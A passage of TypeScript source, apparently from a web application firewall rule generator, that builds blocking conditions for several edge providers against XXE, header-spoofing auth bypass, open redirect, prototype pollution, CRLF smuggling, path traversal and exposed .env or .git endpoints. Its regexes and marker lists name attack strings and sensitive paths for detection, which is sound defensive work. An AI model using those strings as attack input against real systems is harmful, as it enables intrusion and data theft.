                    FieldToMatch: { Body: { OversizeHandling: 'CONTINUE' } },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'xxe_xml_injection': {
      const xxeRegex =
        '<!(?:doctype|entity)\\b[^>]*(?:system|public|file://|http://|https://|expect://|php://)?';
      const awsXxeRegex = '<!(?:doctype|entity)\\b';
      return {
        wirefilterCondition: `(lower(http.request.body.raw) matches "${escapeWirefilterString(xxeRegex)}" or lower(http.request.body.raw) contains "<!entity")`,
        celCondition: `(evaluatePreconfiguredWaf('rce-v33-stable') || (has(request.headers['content-type']) && request.headers['content-type'].lower().contains('xml') && request.query.lower().matches('.*<!(doctype|entity).*')))`,
        fastlyVclCondition:
          '(req.http.Content-Type ~ "(?i)(application/xml|text/xml)" || urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "(?i)<!(doctype|entity)\\b")',
        fastlyBodyBlind: true,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: ['<!doctype', '<!entity', 'system "file://', 'public "'],
        envoyLuaInspectBody: true,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: 'REQUEST_BODY',
        modsecOperator: `@rx ${xxeRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Restrict unexpected XML content types on non-XML routes or guard XML parser endpoints',
        nginxRegexPattern: '(application/xml|text/xml)',
        nginxTargetVar: '$http_header',
        nginxHeaderVar: 'content_type',
        awsStatement: wrapAwsWithScope(
          {
            RegexMatchStatement: {
              RegexString: awsXxeRegex,
              FieldToMatch: { Body: { OversizeHandling: 'CONTINUE' } },
              TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'auth_bypass_missing_auth': {
      const spoofHeader = header ?? 'x-original-url';
      const wireHeader = escapeWirefilterString(spoofHeader);
      const celHeader = escapeCloudArmorCelString(spoofHeader);
      const vclHeader = escapeVclHeaderIdentifier(spoofHeader);
      const nginxHeaderKey = escapeNginxLiteral(spoofHeader).replaceAll('-', '_').toLowerCase();
      return {
        wirefilterCondition:
          spoofHeader === 'x-original-url' || spoofHeader === 'x-rewrite-url'
            ? `(len(http.request.headers["x-original-url"]) > 0 or len(http.request.headers["x-rewrite-url"]) > 0 or (len(http.request.headers["authorization"]) eq 0 and len(http.request.headers["cookie"]) eq 0))`
            : `(len(http.request.headers["${wireHeader}"]) > 0 or (len(http.request.headers["authorization"]) eq 0 and len(http.request.headers["cookie"]) eq 0))`,
        celCondition: `(request.headers['${celHeader}'] != '' || (!has(request.headers['authorization']) && !has(request.headers['cookie'])))`,
        fastlyVclCondition: `(req.http.${vclHeader} || req.http.X-Rewrite-URL || (!req.http.Authorization && !req.http.Cookie))`,
        fastlyBodyBlind: false,
        envoyStrategy: 'rbac_and_lua',
        envoyLuaMarkers: [],
        envoyLuaInspectBody: false,
        envoyLuaCheckAuthHeaders: true,
        envoyRbacHeaderName: spoofHeader,
        envoyRbacHeaderRegex: '.+',
        envoyRbacPathRegex: null,
        envoyIstioKind: 'AuthorizationPolicy',
        modsecVariable: `REQUEST_HEADERS:${escapeModSecurityLiteral(spoofHeader)}|REQUEST_HEADERS:x-rewrite-url`,
        modsecOperator: '@rx .+',
        modsecTransforms: 't:none,t:lowercase',
        modsecPhase: 1,
        nginxConditionDescription: `Block spoofed proxy rewrite header (${spoofHeader}) on edge ingress`,
        nginxRegexPattern: '.+',
        nginxTargetVar: '$http_header',
        nginxHeaderVar: nginxHeaderKey || 'x_original_url',
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  SizeConstraintStatement: {
                    FieldToMatch: { SingleHeader: { Name: escapeAwsWafJsonString(spoofHeader) } },
                    ComparisonOperator: 'GT',
                    Size: 0,
                    TextTransformations: [{ Priority: 0, Type: 'NONE' }],
                  },
                },
                {
                  SizeConstraintStatement: {
                    FieldToMatch: { SingleHeader: { Name: 'x-rewrite-url' } },
                    ComparisonOperator: 'GT',
                    Size: 0,
                    TextTransformations: [{ Priority: 0, Type: 'NONE' }],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'credential_stuffing_rate_abuse': {
      const targetRoute = context.route_path ?? '/login';
      const wireRoute = escapeWirefilterString(targetRoute);
      const celRoute = escapeCloudArmorCelString(targetRoute);
      const rateScopeClauses: Record<string, unknown>[] = [];
      if (context.hostname) {
        rateScopeClauses.push({
          ByteMatchStatement: {
            SearchString: escapeAwsWafJsonString(context.hostname),
            FieldToMatch: { SingleHeader: { Name: 'host' } },
            TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
            PositionalConstraint: 'EXACTLY',
          },
        });
      }
      if (context.http_method) {
        rateScopeClauses.push({
          ByteMatchStatement: {
            SearchString: escapeAwsWafJsonString(context.http_method),
            FieldToMatch: { Method: {} },
            TextTransformations: [{ Priority: 0, Type: 'NONE' }],
            PositionalConstraint: 'EXACTLY',
          },
        });
      }
      rateScopeClauses.push({
        ByteMatchStatement: {
          SearchString: escapeAwsWafJsonString(targetRoute),
          FieldToMatch: { UriPath: {} },
          TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
          PositionalConstraint: 'STARTS_WITH',
        },
      });
      const rateScopeStatement: Record<string, unknown> =
        rateScopeClauses.length > 1
          ? { AndStatement: { Statements: rateScopeClauses } }
          : (rateScopeClauses[0] ?? {});
      return {
        wirefilterCondition: context.route_path
          ? context.http_method
            ? `starts_with(http.request.uri.path, "${wireRoute}")`
            : `http.request.method in {"POST" "PUT" "GET"}`
          : `(starts_with(http.request.uri.path, "${wireRoute}") or starts_with(http.request.uri.path, "/auth/") or starts_with(http.request.uri.path, "/api/auth/"))`,
        celCondition: `request.path.startsWith('${celRoute}')`,
        fastlyVclCondition: `std.tolower(req.url.path) ~ "^${escapeVclRegex(targetRoute.toLowerCase())}"`,
        fastlyBodyBlind: false,
        envoyStrategy: 'local_ratelimit',
        envoyLuaMarkers: [],
        envoyLuaInspectBody: false,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: `^${escapeRegexLiteral(targetRoute.toLowerCase())}`,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: 'REQUEST_URI',
        modsecOperator: `@beginsWith ${escapeModSecurityLiteral(targetRoute.toLowerCase())}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 1,
        nginxConditionDescription:
          'Apply bounded edge rate limiting against credential stuffing and brute-force bursts',
        nginxRegexPattern: escapeNginxRegex(targetRoute),
        nginxTargetVar: '$request_uri',
        nginxHeaderVar: null,
        awsStatement: {
          RateBasedStatement: {
            Limit: 100,
            EvaluationWindowSec: 300,
            AggregateKeyType: 'IP',
            ScopeDownStatement: rateScopeStatement,
          },
        },
        cloudflareEnforceAction: 'managed_challenge',
        awsEnforceAction: 'Challenge',
        isRateLimit: true,
      };
    }

    case 'open_redirect': {
      const targetParam = param ?? 'redirect';
      const wireParam = escapeWirefilterString(targetParam.toLowerCase());
      const celParamRegex = escapeCloudArmorCelString(
        escapeRegexLiteral(targetParam.toLowerCase())
      );
      const fastlyParamRx = escapeVclRegex(targetParam.toLowerCase());
      const redirRegex = `(?:^|&)(?:${paramSafeRegex ?? 'redirect|next|return_to|url|callback'})=(?:https?%3a%2f%2f|https?://|%2f%2f|//|\\\\)`;
      const awsRedirRegex = `(?:^|&)(?:${escapeAwsWafJsonString(escapeRegexLiteral(targetParam.toLowerCase()))}|redirect|next|return_to|url)=(?:https?:|//)`;
      const luaParam = targetParam.toLowerCase();
      return {
        wirefilterCondition: `(lower(http.request.uri.query) contains "${wireParam}=" and lower(http.request.uri.query) matches "${escapeWirefilterString(redirRegex)}")`,
        celCondition: `request.query.lower().matches('.*(${celParamRegex}|redirect|next|return_to|url)=(https?://|https?%3a%2f%2f|//|%2f%2f).*')`,
        fastlyVclCondition: `urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "(?i)(^|&)(${fastlyParamRx}|redirect|next|return_to|url|callback)=(https?://|//|\\\\\\\\)"`,
        fastlyBodyBlind: false,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: [
          `${luaParam}=http://`,
          `${luaParam}=https://`,
          `${luaParam}=//`,
          'redirect=http://',
          'redirect=https://',
          'redirect=//',
          'return_to=http://',
          'return_to=https://',
          'return_to=//',
          'next=https://',
        ],
        envoyLuaInspectBody: false,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: param
          ? `ARGS:${escapeModSecurityLiteral(param)}`
          : 'ARGS:redirect|ARGS:next|ARGS:return_to|ARGS:url|ARGS:callback',
        modsecOperator: '@rx ^(?:https?:|//|\\\\\\\\)',
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Block external-scheme open redirect values in redirect query parameters',
        nginxRegexPattern: `(^|&)(${escapeNginxRegex(targetParam)}|redirect|next|return_to|url)=(https?:|https?%3a|//|%2f%2f)`,
        nginxTargetVar: '$args',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            RegexMatchStatement: {
              RegexString: awsRedirRegex,
              FieldToMatch: { QueryString: {} },
              TextTransformations: [
                { Priority: 0, Type: 'URL_DECODE' },
                { Priority: 1, Type: 'LOWERCASE' },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'graphql_abuse': {
      const gqlRegex = '(?:__schema|__type\\b|introspectionquery)';
      return {
        wirefilterCondition: `(lower(http.request.body.raw) matches "${escapeWirefilterString(gqlRegex)}" or lower(http.request.uri.query) matches "${escapeWirefilterString(gqlRegex)}" or http.request.body.size > 32768)`,
        celCondition: `request.path.lower().contains('graphql') && (request.query.lower().contains('__schema') || request.query.lower().contains('introspectionquery'))`,
        fastlyVclCondition:
          '(urldecode(regsuball(req.url.qs, "\\+", " ")) ~ "(?i)(__schema|__type\\b|introspectionquery)" || req.http.Content-Length ~ "^[0-9]{6,}$")',
        fastlyBodyBlind: true,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: ['__schema', '__type', 'introspectionquery'],
        envoyLuaInspectBody: true,
        envoyLuaMaxBodyBytes: 32_768,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: 'REQUEST_BODY|ARGS',
        modsecOperator: `@rx ${gqlRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Block GraphQL introspection queries in query string and cap request body size',
        nginxRegexPattern: '(__schema|__type|introspectionquery)',
        nginxTargetVar: '$args',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  RegexMatchStatement: {
                    RegexString: gqlRegex,
                    FieldToMatch: { Body: { OversizeHandling: 'CONTINUE' } },
                    TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
                  },
                },
                {
                  RegexMatchStatement: {
                    RegexString: gqlRegex,
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'sensitive_endpoint_exposure': {
      const sensRegex =
        '(?:^/\\.env(?:\\.|$)|^/\\.git(?:/|$)|^/actuator(?:/|$)|^/swagger(?:/|$|\\.)|^/api-docs(?:/|$)|^/debug(?:/|$)|^/metrics(?:/|$)|^/pprof(?:/|$)|^/phpinfo|\\.(?:bak|sql|dump|old|orig|swp|tar\\.gz)$)';
      const awsSensRegex =
        '^/(?:\\.env|\\.git|actuator|swagger|api-docs|debug|metrics|pprof|phpinfo)|\\.(?:bak|sql|dump|old|tar\\.gz)$';
      return {
        wirefilterCondition: context.route_path
          ? `(lower(http.request.uri.path) eq "${escapeWirefilterString(context.route_path.toLowerCase())}" or starts_with(lower(http.request.uri.path), "${escapeWirefilterString(context.route_path.toLowerCase())}"))`
          : `lower(http.request.uri.path) matches "${escapeWirefilterString(sensRegex)}"`,
        celCondition: context.route_path
          ? `request.path.lower().startsWith('${escapeCloudArmorCelString(context.route_path.toLowerCase())}')`
          : `request.path.lower().matches('^/(\\\\.env|\\\\.git|actuator|swagger|api-docs|debug|metrics|pprof|phpinfo).*|.*\\\\.(bak|sql|dump|old|tar\\\\.gz)$')`,
        fastlyVclCondition: context.route_path
          ? `std.tolower(req.url.path) ~ "^${escapeVclRegex(context.route_path.toLowerCase())}"`
          : 'std.tolower(req.url.path) ~ "^/(\\.env|\\.git|actuator|swagger|api-docs|debug|metrics|pprof|phpinfo)|\\.(bak|sql|dump|old|orig|swp|tar\\.gz)$"',
        fastlyBodyBlind: false,
        envoyStrategy: 'rbac_and_lua',
        envoyLuaMarkers: context.route_path
          ? [context.route_path.toLowerCase()]
          : [
              '/.env',
              '/.git',
              '/actuator',
              '/swagger',
              '/api-docs',
              '/debug',
              '/metrics',
              '/pprof',
            ],
        envoyLuaInspectBody: false,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: context.route_path
          ? `(?i)^${escapeRegexLiteral(context.route_path.toLowerCase())}`
          : '(?i)^/(?:\\.env|\\.git|actuator|swagger|api-docs|debug|metrics|pprof|phpinfo).*|.*\\.(?:bak|sql|dump|old|tar\\.gz)$',
        envoyIstioKind: 'AuthorizationPolicy',
        modsecVariable: 'REQUEST_URI',
        modsecOperator: context.route_path
          ? `@beginsWith ${escapeModSecurityLiteral(context.route_path.toLowerCase())}`
          : `@rx ${sensRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:normalisePath,t:lowercase',
        modsecPhase: 1,
        nginxConditionDescription:
          'Block public edge access to sensitive operational or backup endpoints',
        nginxRegexPattern: context.route_path
          ? `^${escapeNginxRegex(context.route_path)}`
          : '^/(\\.env|\\.git|actuator|swagger|api-docs|debug|metrics|pprof|phpinfo)|\\.(bak|sql|dump|old|tar\\.gz)$',
        nginxTargetVar: '$request_uri',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          context.route_path
            ? {
                ByteMatchStatement: {
                  SearchString: escapeAwsWafJsonString(context.route_path.toLowerCase()),
                  FieldToMatch: { UriPath: {} },
                  TextTransformations: [
                    { Priority: 0, Type: 'URL_DECODE' },
                    { Priority: 1, Type: 'LOWERCASE' },
                  ],
                  PositionalConstraint: 'STARTS_WITH',
                },
              }
            : {
                RegexMatchStatement: {
                  RegexString: awsSensRegex,
                  FieldToMatch: { UriPath: {} },
                  TextTransformations: [
                    { Priority: 0, Type: 'URL_DECODE' },
                    { Priority: 1, Type: 'LOWERCASE' },
                  ],
                },
              },
          context,
          context.route_path === null
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'deserialization_prototype_pollution': {
      const deserRegex =
        '(?:__proto__|constructor\\s*\\[?\\s*["\']?prototype|prototype\\s*\\[|ro0ab|aced0005|o:[0-9]+:"[a-z0-9_\\\\]+":)';
      const modsecDeserRegex = deserRegex.replaceAll('"', '\\x22');
      const awsDeserRegex = '(?:__proto__|constructor\\.?prototype|ro0ab|aced0005)';
      return {
        wirefilterCondition: `(lower(http.request.uri.query) matches "${escapeWirefilterString(deserRegex)}" or lower(http.request.body.raw) matches "${escapeWirefilterString(deserRegex)}")`,
        celCondition: `(request.query.lower().contains('__proto__') || request.query.lower().contains('constructor.prototype') || request.path.lower().contains('__proto__'))`,
        fastlyVclCondition:
          'urldecode(req.url) ~ "(?i)(__proto__|constructor\\s*\\[?\\s*[\\x22\']?prototype|prototype\\s*\\[|ro0ab|aced0005)"',
        fastlyBodyBlind: true,
        envoyStrategy: 'lua_body_and_query',
        envoyLuaMarkers: [
          '__proto__',
          'constructor.prototype',
          'constructor["prototype"]',
          "constructor['prototype']",
          'ro0ab',
          'aced0005',
        ],
        envoyLuaInspectBody: true,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: null,
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: 'ARGS|ARGS_NAMES|REQUEST_BODY',
        modsecOperator: `@rx ${modsecDeserRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription:
          'Block prototype pollution and unsafe serialized payload markers',
        nginxRegexPattern:
          '(__proto__|constructor\\.prototype|constructor%5bprototype|rO0AB|aced0005)',
        nginxTargetVar: '$request_uri',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  RegexMatchStatement: {
                    RegexString: awsDeserRegex,
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
                {
                  RegexMatchStatement: {
                    RegexString: awsDeserRegex,
                    FieldToMatch: { Body: { OversizeHandling: 'CONTINUE' } },
                    TextTransformations: [
                      { Priority: 0, Type: 'URL_DECODE' },
                      { Priority: 1, Type: 'LOWERCASE' },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'crlf_header_smuggling': {
      const crlfRegex = '(?:%0d%0a|%0a%0d|%0d|%0a)';
      const awsCrlfRegex = '(?:%0d|%0a)';
      return {
        wirefilterCondition: `(lower(http.request.uri) matches "${escapeWirefilterString(crlfRegex)}" or (len(http.request.headers["transfer-encoding"]) > 0 and len(http.request.headers["content-length"]) > 0))`,
        celCondition: `(request.path.lower().matches('.*(%0d|%0a).*') || request.query.lower().matches('.*(%0d|%0a).*') || (has(request.headers['transfer-encoding']) && has(request.headers['content-length'])))`,
        fastlyVclCondition:
          '(req.url ~ "(?i)(%0d|%0a)" || (req.http.Transfer-Encoding && req.http.Content-Length))',
        fastlyBodyBlind: false,
        envoyStrategy: 'rbac_and_lua',
        envoyLuaMarkers: ['%0d', '%0a'],
        envoyLuaInspectBody: false,
        envoyRbacHeaderName: null,
        envoyRbacHeaderRegex: null,
        envoyRbacPathRegex: '(?i).*(?:%0d|%0a).*',
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: 'REQUEST_URI|REQUEST_HEADERS',
        modsecOperator: '@rx (?:%0d|%0a|\\r|\\n)',
        modsecTransforms: 't:none,t:lowercase',
        modsecPhase: 1,
        nginxConditionDescription: 'Block CRLF header injection sequences in request URI',
        nginxRegexPattern: '(%0d|%0a|%0D|%0A)',
        nginxTargetVar: '$request_uri',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            OrStatement: {
              Statements: [
                {
                  RegexMatchStatement: {
                    RegexString: awsCrlfRegex,
                    FieldToMatch: { UriPath: {} },
                    TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
                  },
                },
                {
                  RegexMatchStatement: {
                    RegexString: awsCrlfRegex,
                    FieldToMatch: { QueryString: {} },
                    TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
                  },
                },
                {
                  AndStatement: {
                    Statements: [
                      {
                        SizeConstraintStatement: {
                          FieldToMatch: { SingleHeader: { Name: 'transfer-encoding' } },
                          ComparisonOperator: 'GT',
                          Size: 0,
                          TextTransformations: [{ Priority: 0, Type: 'NONE' }],
                        },
                      },
                      {
                        SizeConstraintStatement: {
                          FieldToMatch: { SingleHeader: { Name: 'content-length' } },
                          ComparisonOperator: 'GT',
                          Size: 0,
                          TextTransformations: [{ Priority: 0, Type: 'NONE' }],
                        },
                      },
                    ],
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'cors_csrf_guard': {
      const expectedOrigin = context.hostname
        ? `https://${context.hostname}`
        : 'https://app.example.com';
      const wireOrigin = escapeWirefilterString(expectedOrigin);
      const celOrigin = escapeCloudArmorCelString(expectedOrigin);
      const vclOrigin = escapeVclString(expectedOrigin.toLowerCase());
      return {
        wirefilterCondition: `(http.request.method in {"POST" "PUT" "PATCH" "DELETE"} and len(http.request.headers["origin"]) > 0 and not any(http.request.headers["origin"][*] eq "${wireOrigin}"))`,
        celCondition: `(request.method in ['POST', 'PUT', 'PATCH', 'DELETE'] && has(request.headers['origin']) && request.headers['origin'] != '${celOrigin}')`,
        fastlyVclCondition: `(req.method ~ "^(POST|PUT|PATCH|DELETE)$" && req.http.Origin && std.tolower(req.http.Origin) != "${vclOrigin}")`,
        fastlyBodyBlind: false,
        envoyStrategy: 'rbac_and_lua',
        envoyLuaMarkers: [],
        envoyLuaInspectBody: false,
        envoyLuaExpectedOrigin: expectedOrigin.toLowerCase(),
        envoyRbacHeaderName: 'origin',
        envoyRbacHeaderRegex: '.+',
        envoyRbacPathRegex: null,
        envoyIstioKind: 'AuthorizationPolicy',
        modsecVariable: 'REQUEST_HEADERS:Origin',
        modsecOperator: `!@streq ${escapeModSecurityLiteral(expectedOrigin)}`,
        modsecTransforms: 't:none,t:lowercase',
        modsecPhase: 1,
        modsecPreChain: {
          variable: 'REQUEST_METHOD',
          operator: '@rx ^(?:POST|PUT|PATCH|DELETE)$',
          transforms: 't:none',
        },
        nginxConditionDescription: `Guard mutating requests from untrusted Origin headers (allowlist: ${expectedOrigin})`,
        nginxRegexPattern: `^${escapeNginxRegex(expectedOrigin)}$`,
        nginxTargetVar: '$http_header',
        nginxHeaderVar: 'origin',
        awsStatement: wrapAwsWithScope(
          {
            AndStatement: {
              Statements: [
                {
                  RegexMatchStatement: {
                    RegexString: '^(?:POST|PUT|PATCH|DELETE)$',
                    FieldToMatch: { Method: {} },
                    TextTransformations: [{ Priority: 0, Type: 'NONE' }],
                  },
                },
                {
                  SizeConstraintStatement: {
                    FieldToMatch: { SingleHeader: { Name: 'origin' } },
                    ComparisonOperator: 'GT',
                    Size: 0,
                    TextTransformations: [{ Priority: 0, Type: 'NONE' }],
                  },
                },
                {
                  NotStatement: {
                    Statement: {
                      ByteMatchStatement: {
                        SearchString: escapeAwsWafJsonString(expectedOrigin),
                        FieldToMatch: { SingleHeader: { Name: 'origin' } },
                        TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
                        PositionalConstraint: 'EXACTLY',
                      },
                    },
                  },
                },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }

    case 'cve_http_virtual_patch': {
      const knownCve = context.cve_id ? KNOWN_HTTP_CVES[context.cve_id] : undefined;
      const targetHeader = header ?? knownCve?.header ?? null;
      const targetContentType = context.content_type;

      if (targetHeader) {
        const wireHeader = escapeWirefilterString(targetHeader);
        const celHeader = escapeCloudArmorCelString(targetHeader);
        const vclHeader = escapeVclHeaderIdentifier(targetHeader);
        const nginxHeaderKey = escapeNginxLiteral(targetHeader).replaceAll('-', '_').toLowerCase();
        return {
          wirefilterCondition: `len(http.request.headers["${wireHeader}"]) > 0`,
          celCondition: `has(request.headers['${celHeader}']) && request.headers['${celHeader}'] != ''`,
          fastlyVclCondition: `req.http.${vclHeader}`,
          fastlyBodyBlind: false,
          envoyStrategy: 'rbac_and_lua',
          envoyLuaMarkers: [],
          envoyLuaInspectBody: false,
          envoyRbacHeaderName: targetHeader,
          envoyRbacHeaderRegex: '.+',
          envoyRbacPathRegex: null,
          envoyIstioKind: 'AuthorizationPolicy',
          modsecVariable: `REQUEST_HEADERS:${escapeModSecurityLiteral(targetHeader)}`,
          modsecOperator: '@rx .+',
          modsecTransforms: 't:none,t:lowercase',
          modsecPhase: 1,
          nginxConditionDescription: `Block exploit-triggering HTTP header '${targetHeader}' for ${context.cve_id ?? 'HTTP CVE'}`,
          nginxRegexPattern: '.+',
          nginxTargetVar: '$http_header',
          nginxHeaderVar: nginxHeaderKey || 'x_middleware_subrequest',
          awsStatement: wrapAwsWithScope(
            {
              SizeConstraintStatement: {
                FieldToMatch: { SingleHeader: { Name: escapeAwsWafJsonString(targetHeader) } },
                ComparisonOperator: 'GT',
                Size: 0,
                TextTransformations: [{ Priority: 0, Type: 'NONE' }],
              },
            },
            context
          ),
          cloudflareEnforceAction: 'block',
          awsEnforceAction: 'Block',
          isRateLimit: false,
        };
      }

      if (targetContentType) {
        const wireCt = escapeWirefilterString(targetContentType);
        const celCt = escapeCloudArmorCelString(targetContentType);
        return {
          wirefilterCondition: `lower(http.request.headers["content-type"][0]) contains "${wireCt}"`,
          celCondition: `has(request.headers['content-type']) && request.headers['content-type'].lower().contains('${celCt}')`,
          fastlyVclCondition: `std.tolower(req.http.Content-Type) ~ "${escapeVclRegex(targetContentType.toLowerCase())}"`,
          fastlyBodyBlind: false,
          envoyStrategy: 'rbac_and_lua',
          envoyLuaMarkers: [],
          envoyLuaInspectBody: false,
          envoyRbacHeaderName: 'content-type',
          envoyRbacHeaderRegex: `(?i).*${escapeRegexLiteral(targetContentType.toLowerCase())}.*`,
          envoyRbacPathRegex: null,
          envoyIstioKind: 'AuthorizationPolicy',
          modsecVariable: 'REQUEST_HEADERS:Content-Type',
          modsecOperator: `@contains ${escapeModSecurityLiteral(targetContentType)}`,
          modsecTransforms: 't:none,t:lowercase',
          modsecPhase: 1,
          nginxConditionDescription: `Guard vulnerable Content-Type '${targetContentType}' for ${context.cve_id ?? 'HTTP CVE'}`,
          nginxRegexPattern: escapeNginxRegex(targetContentType),
          nginxTargetVar: '$http_header',
          nginxHeaderVar: 'content_type',
          awsStatement: wrapAwsWithScope(
            {
              ByteMatchStatement: {
                SearchString: escapeAwsWafJsonString(targetContentType),
                FieldToMatch: { SingleHeader: { Name: 'content-type' } },
                TextTransformations: [{ Priority: 0, Type: 'LOWERCASE' }],
                PositionalConstraint: 'CONTAINS',
              },
            },
            context
          ),
          cloudflareEnforceAction: 'block',
          awsEnforceAction: 'Block',
          isRateLimit: false,
        };
      }

      // Generic HTTP framework CVE virtual patch (e.g. traversal / abnormal method / CGI soft-hyphen).
      const cveRegex =
        '(?:%ad|\\.\\./|%2e%2e|x-middleware-subrequest|class\\.module\\.classloader)';
      const awsCveRegex = '(?:%ad|\\.\\./|%2e%2e)';
      return {
        wirefilterCondition: `(lower(http.request.uri) matches "${escapeWirefilterString(cveRegex)}" or len(http.request.headers["x-middleware-subrequest"]) > 0)`,
        celCondition: `(evaluatePreconfiguredWaf('cve-canary') || request.path.lower().contains('%2e%2e') || has(request.headers['x-middleware-subrequest']))`,
        fastlyVclCondition:
          '(req.url ~ "(?i)(%ad|\\.\\./|%2e%2e)" || req.http.X-Middleware-Subrequest)',
        fastlyBodyBlind: false,
        envoyStrategy: 'rbac_and_lua',
        envoyLuaMarkers: ['%ad', '../', '%2e%2e', 'class.module.classloader'],
        envoyLuaInspectBody: false,
        envoyRbacHeaderName: 'x-middleware-subrequest',
        envoyRbacHeaderRegex: '.+',
        envoyRbacPathRegex: '(?i).*(?:%ad|\\.\\./|%2e%2e).*',
        envoyIstioKind: 'EnvoyFilter',
        modsecVariable: 'REQUEST_URI|ARGS|REQUEST_HEADERS_NAMES',
        modsecOperator: `@rx ${cveRegex}`,
        modsecTransforms: 't:none,t:urlDecodeUni,t:lowercase',
        modsecPhase: 2,
        nginxConditionDescription: `Temporary virtual-patch signature for ${context.cve_id ?? 'web framework CVE'}`,
        nginxRegexPattern: '(%ad|\\.\\./|%2e%2e)',
        nginxTargetVar: '$request_uri',
        nginxHeaderVar: null,
        awsStatement: wrapAwsWithScope(
          {
            RegexMatchStatement: {
              RegexString: awsCveRegex,
              FieldToMatch: { UriPath: {} },
              TextTransformations: [
                { Priority: 0, Type: 'URL_DECODE' },
                { Priority: 1, Type: 'LOWERCASE' },
              ],
            },
          },
          context
        ),
        cloudflareEnforceAction: 'block',
        awsEnforceAction: 'Block',
        isRateLimit: false,
      };
    }
  }
}

function buildRolloutSteps(auditAction: string, enforceAction: string, ttlDays: number): string[] {
  return [
    'Confirm target route, hostname, and method scope against staging or production access logs before rollout.',
    `Deploy this temporary rule in audit-first mode (${auditAction}) and pair it with the tracked Remediation Follow-Up in Panoptes.`,
    'Observe audit logs and false-positive telemetry for 24 to 72 hours (at least one full business and CI cycle).',
    `Switch to enforce mode (${enforceAction}) only after verifying legitimate traffic is unaffected, with a bounded TTL of at most ${ttlDays} days.`,
    'Retire and remove the temporary edge rule after the root-cause fix is deployed and verified absent by Panoptes.',
  ];
}

function buildCloudflareRule(
  attackClass: WafAttackClass,
  mitigationKind: MitigationKind,
  spec: AttackSignatureSpec,
  context: WafExtractedContext,
  targetScope: string,
  fpRisk: FalsePositiveRisk,
  fpNotes: readonly string[],
  coverageGaps: readonly string[],
  ttlDays: number
): WafProviderRule {
  const ruleName = buildRuleName('cloudflare', attackClass, context);
  const scopePrefix = buildWirefilterScopePrefix(context);
  const coreExpr =
    scopePrefix.length > 0
